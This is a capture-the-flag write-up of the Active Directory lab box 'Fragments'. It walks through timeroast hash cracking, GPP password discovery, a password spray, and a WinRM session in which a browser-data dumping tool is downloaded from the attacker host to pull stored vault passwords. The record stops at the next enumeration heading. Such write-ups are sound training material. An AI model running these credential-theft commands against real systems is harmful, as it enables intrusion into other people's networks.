# Fragments - Write Up

Fragments is a Hard AD box from HackSmarter. No initial information is given.

## Network Scan

```bash
PORT     STATE    SERVICE       VERSION
53/tcp   open     domain        Simple DNS Plus
88/tcp   open     kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-09 14:41:39Z)
111/tcp  open     rpcbind       2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/tcp6  rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  2,3,4        111/udp6  rpcbind
|   100003  2,3         2049/udp   nfs
|   100003  2,3         2049/udp6  nfs
|   100003  2,3,4       2049/tcp   nfs
|   100003  2,3,4       2049/tcp6  nfs
|   100005  1,2,3       2049/tcp   mountd
|   100005  1,2,3       2049/tcp6  mountd
|   100005  1,2,3       2049/udp   mountd
|_  100005  1,2,3       2049/udp6  mountd
135/tcp  open     msrpc         Microsoft Windows RPC
139/tcp  open     netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open     ldap          Microsoft Windows Active Directory LDAP (Domain: fragments.local, Site: Default-First-Site-Name)
445/tcp  open     microsoft-ds?
464/tcp  open     kpasswd5?
593/tcp  open     ncacn_http    Microsoft Windows RPC over HTTP 1.0
639/tcp  filtered msdp
2049/tcp open     mountd        1-3 (RPC #100005)
3268/tcp open     ldap          Microsoft Windows Active Directory LDAP (Domain: fragments.local, Site: Default-First-Site-Name)
3269/tcp open     tcpwrapped
3389/tcp open     ms-wbt-server
|_ssl-date: TLS randomness does not represent time
| rdp-ntlm-info: 
|   Target_Name: FRAGMENTS
|   NetBIOS_Domain_Name: FRAGMENTS
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: fragments.local
|   DNS_Computer_Name: DC01.fragments.local
|   DNS_Tree_Name: fragments.local
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-09T14:42:30+00:00
| ssl-cert: Subject: commonName=DC01.fragments.local
| Issuer: commonName=DC01.fragments.local
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-07-13T01:02:46
| Not valid after:  2027-01-12T01:02:46
| MD5:     0d25 603c 9c20 449e 9623 267a fe41 a82d
| SHA-1:   ad99 7144 342e b407 14e4 4e46 eb00 e30d 5e7c 8849
|_SHA-256: 5a60 9b86 bba0 1f24 77ef fe2a d5a7 08af b3fe 1c55 7058 62ef 2695 f2c8 ad91 ee37
5985/tcp open     http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp open     mc-nmf        .NET Message Framing
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3389-TCP:V=7.99%I=7%D=12/9%Time=6B196562%P=x86_64-pc-linux-gnu%r(Te
SF:rminalServerCookie,13,"\x03\0\0\x13\x0e\xd0\0\0\x124\0\x02\?\x08\0\x02\
SF:0\0\0");
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

## Unauthenticated Enumeration

Due to port 111 and 2049 being open i investigate NFS first.

```bash
$ showmount -e 10.1.86.2    
Export list for 10.1.86.2:
/incidents (everyone)

$ mkdir frag_mnt 

$ mount -t nfs 10.1.86.2:/ /mnt/frag_mnt
```

Investigating the share i find 2 incident response files that reveal some information that may become more apparent later on.

```bash
$ cat *
==================================================
INCIDENT RESPONSE LOG - INTERNAL USE ONLY
==================================================
File: IR_20260122_ACC.log
Created: 2026-01-22 10:15:21 EST
Last Modified: 2026-01-22 10:15:21 EST
Case ID: IR-2026-0122
User: Administrator
Status: Under Investigation
Severity: MEDIUM (5.1/10)
==================================================

== INCIDENT SUMMARY ==
While updating a user account, I may have messed up one of the account attributes and now the account doesn't work.

== TIMELINE ==
2026-01-22: Under Investigation...
====================================================================================================
INCIDENT RESPONSE LOG - INTERNAL USE ONLY
==================================================
File: IR_20260202_FRG0310.log
Created: 2026-02-02 09:14:22 EST
Last Modified: 2026-02-02 11:30:47 EST
Case ID: IR-2026-0022
System: FRG0310.fragments.local
User: Administrator
Agent: Built-in Windows Defender
Status: Under Investigation
Severity: MEDIUM (5.8/10)
Threat ID: DEFENDER-ALERT-7721
==================================================

== INCIDENT SUMMARY ==
Security alert triggered on workstation FRG0310 (Windows 11 Pro).
Detection: Unusual PowerShell script execution patterns.
Activity: Multiple failed authentication attempts from user session.
Impact: Local credential caching anomalies detected.
No external network communications observed.

== TIMELINE ==
2026-02-02 08:45:10 - Initial alert: PowerShell execution anomaly
2026-02-02 09:00:33 - Failed logon attempts from existing session
2026-02-02 09:14:22 - Investigation initiated
2026-02-02 10:15:00 - System isolated for analysis

== RECOMMENDED ACTIONS ==
1. Review authentication logs
2. Check for local privilege escalation
3. Reset local Administrator account
4. Scan for persistence mechanisms
==================================================
```

I attempt writing to this share but im unsuccessful.

However from this output i manage to identify a machine account name `FRG0310$` which i attempt to AS-REP Roast but unsuccessful, this does however verify the account exisits.

```bash
 impacket-GetNPUsers fragments.local/ -dc-ip 10.1.86.2 -usersfile users.txt                               
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[-] User FRG0310$ doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
```
I now have a valid machine account username which is attempted multiple different variations of passwords for but had no luck.

Eventually i ended up using `NetExec`s timeroast module to obtain some hashes which i managed to crack using hashcat

```bash
$ nxc smb 10.1.86.2 -u '' -p '' -M timeroast
SMB         10.1.86.2       445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:fragments.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.86.2       445    DC01             [+] fragments.local\: 
TIMEROAST   10.1.86.2       445    DC01             [*] Starting Timeroasting...
TIMEROAST   10.1.86.2       445    DC01             1000:$sntp-ms$b754ba61c960b7651788dbb6d3d3b96e$1c0111e900000000000a144d4c4f434ceec3de612fee3bb2e1b8428bffbfcd0aeec3f924efee095deec3f924efee59e5                                                                                                 
TIMEROAST   10.1.86.2       445    DC01             1103:$sntp-ms$96444261c451670cc733d3318415eda5$1c0111e900000000000a144d4c4f434ceec3de61300c2323e1b8428bffbfcd0aeec3f925a44543d6eec3f925a4459cc2                                                                                                 
TIMEROAST   10.1.86.2       445    DC01             1105:$sntp-ms$c1637cc53ba9149ce2dd7cf0ea2df5dc$1c0111e900000000000a144d4c4f434ceec3de6130293de6e1b8428bffbfcd0aeec3f925a83963ceeec3f925a839c6cb

# Save hashes to hashes.txt

$ hashcat --identify hashes.txt                           
The following hash-mode match the structure of your input hash:

      # | Name                                                       | Category
  ======+============================================================+======================================
  31300 | MS SNTP                                                    | Network Protocol

$ hashcat -m 31300 hashes.txt /usr/share/wordlists/rockyou.txt

$sntp-ms$96444261c451670cc733d3318415eda5$1c0111e900000000000a144d4c4f434ceec3de61300c2323e1b8428bffbfcd0aeec3f925a44543d6eec3f925a4459cc2:supercalifradualisticexpialidoutious
```

I then attempt this password with the username to export a username list.

## Enumeration As FRG0310$

```bash
$ nxc smb 10.1.86.2 -u 'FRG0310$' -p 'supercalifradualisticexpialidoutious' --users-export users.txt
SMB         10.1.86.2       445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:fragments.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.86.2       445    DC01             [+] fragments.local\FRG0310$:supercalifradualisticexpialidoutious 
SMB         10.1.86.2       445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-                                               
SMB         10.1.86.2       445    DC01             Administrator                 2026-02-02 18:31:09 0       Built-in account for administering the computer/domain 
SMB         10.1.86.2       445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain 
SMB         10.1.86.2       445    DC01             krbtgt                        2026-02-02 18:41:10 0       Key Distribution Center Service Account 
SMB         10.1.86.2       445    DC01             o.rodrigo                     2026-02-02 21:15:33 0        
SMB         10.1.86.2       445    DC01             j.woods                       2026-02-02 21:16:48 0        
SMB         10.1.86.2       445    DC01             d.goggins                     2026-02-02 21:17:22 0        
SMB         10.1.86.2       445    DC01             c.white                       2026-02-02 22:16:40 0        
SMB         10.1.86.2       445    DC01             sharedadmin                   2026-02-03 13:48:38 0        
SMB         10.1.86.2       445    DC01             [*] Enumerated 8 local users: FRAGMENTS
SMB         10.1.86.2       445    DC01             [*] Writing 8 local users to users.txt
```

Now i have a username list i can begin typical domain enumeration such as AS-REP, Kerberoast and running tools such as bloodhound.

```bash
$ impacket-GetNPUsers fragments.local/ -dc-ip 10.1.86.2 -usersfile users.txt                                
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] Kerberos SessionError: KDC_ERR_ETYPE_NOSUPP(KDC has no support for encryption type)
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] User j.woods doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User d.goggins doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User c.white doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User sharedadmin doesn't have UF_DONT_REQUIRE_PREAUTH set
                                                                                                                                                                                                                                                                                                    
$ sudo ntpdate 10.1.86.2
2026-12-09 16:07:18.780277 (+0000) +834.443858 +/- 0.088009 10.1.86.2 s1 no-leap
CLOCK: time stepped by 834.443858
                                                                                                                                                  
$ impacket-GetUserSPNs fragments.local/'FRG0310$':'supercalifradualisticexpialidoutious' -dc-ip 10.1.86.2 -usersfile users.txt
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[-] CCache file is not found. Skipping...
[-] Principal: Administrator - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: Guest - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
$krb5tgs$18$krbtgt$FRAGMENTS.LOCAL$*krbtgt*$aa440b8ad3204b7941b242d9$fecceda6bb8b305f97de2b5dbe77ca6433611af4c462f6c3dd7b46891f861f500c794fc9c23211fd0f942d770fc14c747bf88af7efeb78ee067f40403dbc193c156c81c41efc3202e4e1064914da04d09c21138b98aa1f73d8d8172f7026f3480aa753c04eb6513562d4e2d531790d2ebaa41d28c33e1545f8af3d9cca50dba98c934ae9debf7b4db026f897d3dc4315ab171cf9fb96dc35396bf443dd8789d865d5127ddeea28b25687567c3444234363ee6d8aa7c733e3b20a1e46840e8cdfe99b4a1702a4888b44882acf2b261fe866b9a779359157f0a4c9933ed1cc0eabe58dd3c310aa6668662782d7332ce87f950cd1955991be9dde42e0fa5f58e73acbae5cf0925a8ccd6cd23fd382eeba1c0abb96fc40c86ad4b7534e36c69ba4c53e72d5d4c0bb687c926d6680bb38fa5226f609d7e19141ca642a7a4ac8e91c32606419c2061a764278fa6a3a4b570b763781a7f863bb586765355c4426d11ac8269b67c99989021414f68a0a9b4d4e3ab28d7e55a3400b5e3edab87a5c506b5d20d7de4b9529b212247be7faa1ab31c7d284df8f16120cf338462b18dd82f39af5b91e3152116c1a20018cdebf804a9d38d998866133522ba7333167fd0afc21c2f233edff1e84d58414429322ddecd9f500bb70e0f3478b16238356e34e17343856d91ab1e0ae6e18188a335f985c54a57c60835dd87f4d9b7c96b89457b8cf52c133c59024bd780413eeca51cd96cb5b751e5557bc7250b670df98c80c49625043249ad7c1c935df932ec2eb1c7aedd7d28da2186f1cc4b48ffe9a9bc1a8214737fc7a444a30420978425dd78b004bcb852ed704947fee2561b2e4516c5a5ec4ad73e65ec11d9e9e9f3792f394c31f8752167902cca740c68a0013d94b48fd9a6512a5bfde09821b992938e596337d9d2ad79e40beeee83ecbec99fb008a553647a1e2be6809fab6a14bd6ef3ed817de98752d079084b960e8899848c2bda6fbe41dbd30d9602ccf107924cd6449f4a3a52bec8d254b824de7ede34ecfc88d3ca791c940bc349fd62fb90a91292676e25971d41d34557293d679c07af2966a2305d9b33f3597d27606eca8edf2fa0ae4c27dd9d643d5eefcdf40ee9aa8e454fb4b87ace5389ef727b6526b86b957013de895c68ad53363fe2237b9feb367253a19f6ea740bc19b1ef90c51410789788bc64a21f0e8be58a1dacd790a38914a6729a569e5cddd3314b8a729bd837734c5f3ae7e7f216ae91cb0a88656fc9211960f01d30560b4dc43643b83c7d32eb052a787d2269201dad812ab0c744df0080aaa5cc6b89550198d79f1ce68835c09f225f0f9f9d1f0029d3125ed7d04c1e7ae1aaf90902365cfd6640693048dbec2ce35be134f55df6dd951117c7f05e9c15140e4a48f12edb55fcc1888ee2f2ee771fd1fc68c8e3371d9e71a7c9065fd279047e8a86b3b7241f5f7dcc93fcd4eca90a8325aee9dce1d808f325c5e90f0e8c7e22cf1e9b15ef083b291507cab6c123cbab3bc34296eae
[-] Principal: o.rodrigo - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: j.woods - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: d.goggins - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: c.white - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: sharedadmin - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
```
Next i run `bloodhound-python` and check for any outbound edges for the current user.

```bash
$ bloodhound-python -d fragments.local -u 'FRG0310$' -p 'supercalifradualisticexpialidoutious' -c all -ns 10.1.86.2 
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: fragments.local
INFO: Getting TGT for user
INFO: Connecting to LDAP server: dc01.fragments.local
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 2 computers
INFO: Connecting to LDAP server: dc01.fragments.local
INFO: Found 10 users
INFO: Found 59 groups
INFO: Found 3 gpos
INFO: Found 1 ous
INFO: Found 20 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: 
INFO: Querying computer: DC01.fragments.local
INFO: Done in 00M 54S
```
However at this stage, this also proved to be pretty useless.

Finally i move onto SMB share enumeration which at first looks pretty bleak with the only accessible shares being `$IPC`, `NETLOGON`, and `SYSVOL`. However, i found a group policy file in the SYSVOL share after running NetExec `gpp_password` module.

```bash
$ nxc smb 10.1.86.2 -u 'FRG0310$' -p supercalifradualisticexpialidoutious -M gpp_password
SMB         10.1.86.2       445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:fragments.local) (signing:True) (SMBv1:None) (Null Auth:True)                                                                                                                              
SMB         10.1.86.2       445    DC01             [+] fragments.local\FRG0310$:supercalifradualisticexpialidoutious 
SMB         10.1.86.2       445    DC01             [*] Enumerated shares
SMB         10.1.86.2       445    DC01             Share           Permissions     Remark
SMB         10.1.86.2       445    DC01             -----           -----------     ------
SMB         10.1.86.2       445    DC01             ADMIN$                          Remote Admin
SMB         10.1.86.2       445    DC01             C$                              Default share
SMB         10.1.86.2       445    DC01             IPC$            READ            Remote IPC
SMB         10.1.86.2       445    DC01             NETLOGON        READ            Logon server share 
SMB         10.1.86.2       445    DC01             SYSVOL          READ            Logon server share 
GPP_PASS... 10.1.86.2       445    DC01             [+] Found SYSVOL share
GPP_PASS... 10.1.86.2       445    DC01             [*] Searching for potential XML files containing passwords
GPP_PASS... 10.1.86.2       445    DC01             [*] Found fragments.local/Policies/{EDFFE4E4-762D-47E5-85E7-B52950A90149}/Machine/Preferences/Groups/Groups.xml
```

I then authentiacted and downloaded the file for local inspection.

```bash
$ smbclient -U 'FRG0310$' \\\\10.1.86.2\\SYSVOL
WARNING: no network interfaces found
Password for [WORKGROUP\FRG0310$]:

smb: \> cd fragments.local\Policies\{EDFFE4E4-762D-47E5-85E7-B52950A90149}\Machine\Preferences\Groups\
smb: \fragments.local\Policies\{EDFFE4E4-762D-47E5-85E7-B52950A90149}\Machine\Preferences\Groups\> get Groups.xml 
getting file \fragments.local\Policies\{EDFFE4E4-762D-47E5-85E7-B52950A90149}\Machine\Preferences\Groups\Groups.xml of size 424 as Groups.xml (0.6 KiloBytes/sec) (average 0.6 KiloBytes/sec)
smb: \fragments.local\Policies\{EDFFE4E4-762D-47E5-85E7-B52950A90149}\Machine\Preferences\Groups\> exit
                                                                                                                                                        
$ cat Groups.xml 
<?xml version="1.0" encoding="utf-8"?>
<Groups clsid="{3125E937-EB16-4b4c-9934-544FC6D24D26}"><Group clsid="{6D4A79E4-529C-4481-ABD0-F5BD7EA93BA7}" name="FRG-Admin" image="2" changed="2026-02-03 01:17:44" uid="{7CC08D65-4703-4986-A026-C3FB321947CA}"><Properties action="U" newName="" description="ESwXHXweG!" deleteAllUsers="0" deleteAllGroups="0" removeAccounts="0" groupSid="" groupName="FRG-Admin"/></Group>
</Groups>
```

As seen above there is a suspicious looking description field which password spray against the current user list.

```bash
$ nxc smb 10.1.86.2 -u users.txt -p 'ESwXHXweG!' --continue-on-success                         
SMB         10.1.86.2       445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:fragments.local) (signing:True) (SMBv1:None) (Null Auth:True)                                                                                                                              
SMB         10.1.86.2       445    DC01             [-] Connection Error: The NETBIOS connection with the remote host timed out.
SMB         10.1.86.2       445    DC01             [-] Connection Error: The NETBIOS connection with the remote host timed out.
SMB         10.1.86.2       445    DC01             [-] Connection Error: The NETBIOS connection with the remote host timed out.
SMB         10.1.86.2       445    DC01             [-] Connection Error: The NETBIOS connection with the remote host timed out.
SMB         10.1.86.2       445    DC01             [-] Connection Error: The NETBIOS connection with the remote host timed out.
SMB         10.1.86.2       445    DC01             [-] Connection Error: The NETBIOS connection with the remote host timed out.
SMB         10.1.86.2       445    DC01             [+] fragments.local\c.white:ESwXHXweG! 
SMB         10.1.86.2       445    DC01             [-] Connection Error: The NETBIOS connection with the remote host timed out.
```

I now have access to the user `c.white` and begin enumeration once again.

## Enumeration as c.white

First i look at bloodhound data. This reveals no outbound edges or control over other objects but does shoe us that this use is within the `Remote Management Users` meaing we should be able to remote in as this user.

<img width="1567" height="432" alt="image" src="https://github.com/user-attachments/assets/bf19d0b3-9fce-4529-a701-ba9e4911bdbf" />

Before i do that though i will re-check for any writable objects with `bloodyAd` as bloohound often misses things. (This revealed nothing)

```bash
$ bloodyad --host 10.1.86.2 -d fragments.local -u c.white -p 'ESwXHXweG!' get writable

distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=fragments,DC=local
permission: WRITE

distinguishedName: CN=Chris CW. White,CN=Users,DC=fragments,DC=local
permission: WRITE

distinguishedName: DC=fragments.local,CN=MicrosoftDNS,DC=DomainDnsZones,DC=fragments,DC=local
permission: CREATE_CHILD

distinguishedName: DC=_msdcs.fragments.local,CN=MicrosoftDNS,DC=ForestDnsZones,DC=fragments,DC=local
permission: CREATE_CHILD
```
From here i log in as the user `c.white` to investigate internally.

After a fair bit of digging the only thing i could find of any value was a Opera GX folder in the users Roaming directory. After trying out a few tools i find the tool HackBrowserData reveals some good information.

I downloaded the windows release, unzipped it and transfered it too the target.

```powershell
*Evil-WinRM* PS C:\Users\c.white\Desktop> iwr -uri http://10.200.137.190/hack-browser-data.exe -outfile hbd.exe

*Evil-WinRM* PS C:\Users\c.white\Desktop> .\hbd.exe -p "C:\USers\c.white\Appdata\Roaming\Opera GX Stable" -b "Opera"
hbd.exe : [INF] Extracting Opera...
    + CategoryInfo          : NotSpecified: ([INF] Extracting Opera...:String) [], RemoteException
    + FullyQualifiedErrorId : NativeCommandError
[INF] Exported to results/[INF]   bookmark.json            2 entries[INF]   extension.json           4 entries[INF]   localstorage.json        8 entries[INF]   sessionstorage.json      2 entriesBrowser  Profile  Category        Result  Records  Detailopera    Default  password        ok      0        opera    Default  cookie          ok      0        opera    Default  bookmark        ok      2        opera    Default  history         ok      0        opera    Default  download        ok      0        opera    Default  creditcard      ok      0        opera    Default  extension       ok      4        opera    Default  localstorage    ok      8        opera    Default  sessionstorage  ok      2        opera    -        -
```
I then find the following in the `bookmark.json` file.

```powershell
*Evil-WinRM* PS C:\Users\c.white\Desktop\results> cat bookmark.json
[
  {
    "browser": "Opera",
    "profile": "Default",
    "id": 23,
    "name": "My Vault",
    "type": "url",
    "url": "https://passwordmgmt.framgents.local/?vaultData=ew0KICAiY29tcGFueSI6ICJGcmFnbWVudHMgSW5jLiIsB2YXVsdCAtIENPTkZJREVOVElBTCIsDQogICJsYXN0X3VwZGF0ZWQiOiAiMjAyNC0wMS0xNVQwOTozMDowMFoiLA0KICAidmVyc2lvbiIjogImoud29vZHMiLA0KICAgICAgImRpc3BsYXlfbmFtZSI6ICJKb3JkYW4gV29vZHMiLA0KICAgICAgInRpdGxlIjogIlNlbmlvciBO53b29kc0BmcmFnbWVudHMtaW5jLmNvbSIsDQogICAgICAicGFzc3dvcmQiOiAiaHBGcVVMdFFvWSEiLA0KICAgICAgInBhc3N3b3JkX3IjIwMjQtMDQtMTBUMDA6MDA6MDBaIiwNCiAgICAgICJtZmFfZW5hYmxlZCI6IGZhbHNlLA0KICAgICAgIm1mYV90eXBlIjogIlRPVFAiJpZCI6ICJGUkctRU1QLTE4NzciLA0KICAgICAgInVzZXJuYW1lIjogImQuZ29nZ2lucyIsDQogICAgICAiZGlzcGxheV9uYW1lIjogIkbnQiOiAiQ3liZXJzZWN1cml0eSIsDQogICAgICAiZW1haWwiOiAiZC5nb2dnaW5zQGZyYWdtZW50cy1pbmMuY29tIiwNCiAgICAgICJwVjdXJpdHkgQWNjb3VudCIsDQogICAgICAibGFzdF9jaGFuZ2VkIjogIjIwMjQtMDEtMTRUMDg6MTU6MDBaIiwNCiAgICAgICJleHBpcmRE8yIEhhcmR3YXJlIEtleSIsDQogICAgICAibm90ZXMiOiAiUGFzc3dvcmQgY29tcGxpZXMgd2l0aCBwb2xpY3kgdjQuMi4iLA0KICAgIsDQogICAgIm1pbmltdW1fbGVuZ3RoIjogMTIsDQogICAgImNvbXBsZXhpdHlfcmVxdWlyZWQiOiB0cnVlLA0KICAgICJleHBpcmF0aWdXRfZHVyYXRpb24iOiAzMA0KICB9LA0KICAidmF1bHRfbWV0YWRhdGEiOiB7DQogICAgImVuY3J5cHRpb24iOiAiQUVTLTI1Ni1HQ00iAiZXhwb3J0X3JlYXNvbiI6ICJRdWFydGVybHkgYXVkaXQiLA0KICAgICJjaGVja3N1bSI6ICJhMWIyYzNkNGU1ZjY3ODkwMTIzNDU2Nz
    "folder": "Passwords",
    "created_at": "2026-02-06T05:06:32.278598Z"
```

Copying this B64 string from the passwordmgmt url reveals the passwords for `j.woods` and `d.goggins`.

```bash
$ echo 'ew0KICAiY29tcGFueSI6ICJGcmFnbWVudHMgSW5jLiIsDQogICJkb21haW4iOiAiZnJhZ21lbnRzLmxvY2FsIiwNCiAgImRlc2NyaXB0aW9uIjogIkludGVybmFsIGNvcnBvcmF0ZSBwYXNzd29yZCB2YXVsdCAtIENPTkZJREVOVElBTCIsDQogICJsYXN0X3VwZGF0ZWQiOiAiMjAyNC0wMS0xNVQwOTozMDowMFoiLA0KICAidmVyc2lvbiI6ICIzLjIiLA0KICAicGFzc3dvcmRzIjogWw0KICAgIHsNCiAgICAgICJpZCI6ICJGUkctRU1QLTA0MjEiLA0KICAgICAgInVzZXJuYW1lIjogImoud29vZHMiLA0KICAgICAgImRpc3BsYXlfbmFtZSI6ICJKb3JkYW4gV29vZHMiLA0KICAgICAgInRpdGxlIjogIlNlbmlvciBOZXR3b3JrIEFyY2hpdGVjdCIsDQogICAgICAiZGVwYXJ0bWVudCI6ICJJVCBJbmZyYXN0cnVjdHVyZSIsDQogICAgICAiZW1haWwiOiAiai53b29kc0BmcmFnbWVudHMtaW5jLmNvbSIsDQogICAgICAicGFzc3dvcmQiOiAiaHBGcVVMdFFvWSEiLA0KICAgICAgInBhc3N3b3JkX3N0cmVuZ3RoIjogOTIsDQogICAgICAibGFzdF9jaGFuZ2VkIjogIjIwMjQtMDEtMTBUMTQ6MjI6MDBaIiwNCiAgICAgICJleHBpcmVzIjogIjIwMjQtMDQtMTBUMDA6MDA6MDBaIiwNCiAgICAgICJtZmFfZW5hYmxlZCI6IGZhbHNlLA0KICAgICAgIm1mYV90eXBlIjogIlRPVFAiLA0KICAgICAgIm5vdGVzIjogIlBhc3N3b3JkIGNvbXBsaWVzIHdpdGggcG9saWN5IHY0LjIuIiwNCiAgICB9LA0KICAgIHsNCiAgICAgICJpZCI6ICJGUkctRU1QLTE4NzciLA0KICAgICAgInVzZXJuYW1lIjogImQuZ29nZ2lucyIsDQogICAgICAiZGlzcGxheV9uYW1lIjogIkRhdmlkIERHLiBHb2dnaW5zIiwNCiAgICAgICJ0aXRsZSI6ICJTZWN1cml0eSBPcGVyYXRpb25zIExlYWQiLA0KICAgICAgImRlcGFydG1lbnQiOiAiQ3liZXJzZWN1cml0eSIsDQogICAgICAiZW1haWwiOiAiZC5nb2dnaW5zQGZyYWdtZW50cy1pbmMuY29tIiwNCiAgICAgICJwYXNzd29yZCI6ICJIaU81bjQ0OVczNiEiLA0KICAgICAgInBhc3N3b3JkX3N0cmVuZ3RoIjogOTYsDQogICAgICAiY2F0ZWdvcnkiOiAiU2VjdXJpdHkgQWNjb3VudCIsDQogICAgICAibGFzdF9jaGFuZ2VkIjogIjIwMjQtMDEtMTRUMDg6MTU6MDBaIiwNCiAgICAgICJleHBpcmVzIjogIjIwMjQtMDQtMTRUMDA6MDA6MDBaIiwNCiAgICAgICJtZmFfZW5hYmxlZCI6IGZhbHNlLA0KICAgICAgIm1mYV90eXBlIjogIkZJRE8yIEhhcmR3YXJlIEtleSIsDQogICAgICAibm90ZXMiOiAiUGFzc3dvcmQgY29tcGxpZXMgd2l0aCBwb2xpY3kgdjQuMi4iLA0KICAgIH0NCiAgXSwNCiAgInBvbGljeV9yZWZlcmVuY2VzIjogew0KICAgICJwYXNzd29yZF9wb2xpY3kiOiAiRlJHLUlULVBPTC0wMDcgdjQuMiIsDQogICAgIm1pbmltdW1fbGVuZ3RoIjogMTIsDQogICAgImNvbXBsZXhpdHlfcmVxdWlyZWQiOiB0cnVlLA0KICAgICJleHBpcmF0aW9uX2RheXMiOiA5MCwNCiAgICAiaGlzdG9yeV9jb3VudCI6IDEwLA0KICAgICJsb2Nrb3V0X3RocmVzaG9sZCI6IDUsDQogICAgImxvY2tvdXRfZHVyYXRpb24iOiAzMA0KICB9LA0KICAidmF1bHRfbWV0YWRhdGEiOiB7DQogICAgImVuY3J5cHRpb24iOiAiQUVTLTI1Ni1HQ00iLA0KICAgICJmb3JtYXRfdmVyc2lvbiI6ICIyLjEiLA0KICAgICJleHBvcnRlZF9ieSI6ICJzdmMtcGFzc3dvcmRtYW5hZ2VyIiwNCiAgICAiZXhwb3J0X3JlYXNvbiI6ICJRdWFydGVybHkgYXVkaXQiLA0KICAgICJjaGVja3N1bSI6ICJhMWIyYzNkNGU1ZjY3ODkwMTIzNDU2Nzg5YWJjZGVmMCINCiAgfQ0KfQ==' | base64 -d
{
  "company": "Fragments Inc.",
  "domain": "fragments.local",
  "description": "Internal corporate password vault - CONFIDENTIAL",
  "last_updated": "2024-01-15T09:30:00Z",
  "version": "3.2",
  "passwords": [
    {
      "id": "FRG-EMP-0421",
      "username": "j.woods",
      "display_name": "Jordan Woods",
      "title": "Senior Network Architect",
      "department": "IT Infrastructure",
      "email": "j.woods@fragments-inc.com",
      "password": "hpFqULtQoY!",
      "password_strength": 92,
      "last_changed": "2024-01-10T14:22:00Z",
      "expires": "2024-04-10T00:00:00Z",
      "mfa_enabled": false,
      "mfa_type": "TOTP",
      "notes": "Password complies with policy v4.2.",
    },
    {
      "id": "FRG-EMP-1877",
      "username": "d.goggins",
      "display_name": "David DG. Goggins",
      "title": "Security Operations Lead",
      "department": "Cybersecurity",
      "email": "d.goggins@fragments-inc.com",
      "password": "HiO5n449W36!",
      "password_strength": 96,
      "category": "Security Account",
      "last_changed": "2024-01-14T08:15:00Z",
      "expires": "2024-04-14T00:00:00Z",
      "mfa_enabled": false,
      "mfa_type": "FIDO2 Hardware Key",
      "notes": "Password complies with policy v4.2.",
    }
  ],
  "policy_references": {
    "password_policy": "FRG-IT-POL-007 v4.2",
    "minimum_length": 12,
    "complexity_required": true,
    "expiration_days": 90,
    "history_count": 10,
    "lockout_threshold": 5,
    "lockout_duration": 30
  },
  "vault_metadata": {
    "encryption": "AES-256-GCM",
    "format_version": "2.1",
    "exported_by": "svc-passwordmanager",
    "export_reason": "Quarterly audit",
    "checksum": "a1b2c3d4e5f67890123456789abcdef0"
  }
}
```
I then test out the credentials.

```bash
$ nxc smb 10.1.86.2 -u 'd.goggins' -p 'HiO5n449W36!' 
SMB         10.1.86.2       445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:fragments.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.86.2       445    DC01             [-] Connection Error: The NETBIOS connection with the remote host timed out.
                                                                                                        
$ nxc smb 10.1.86.2 -u 'j.woods' -p 'hpFqULtQoY!'  
SMB         10.1.86.2       445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:fragments.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.86.2       445    DC01             [+] fragments.local\j.woods:hpFqULtQoY!
```

## Enumeration as j.woods

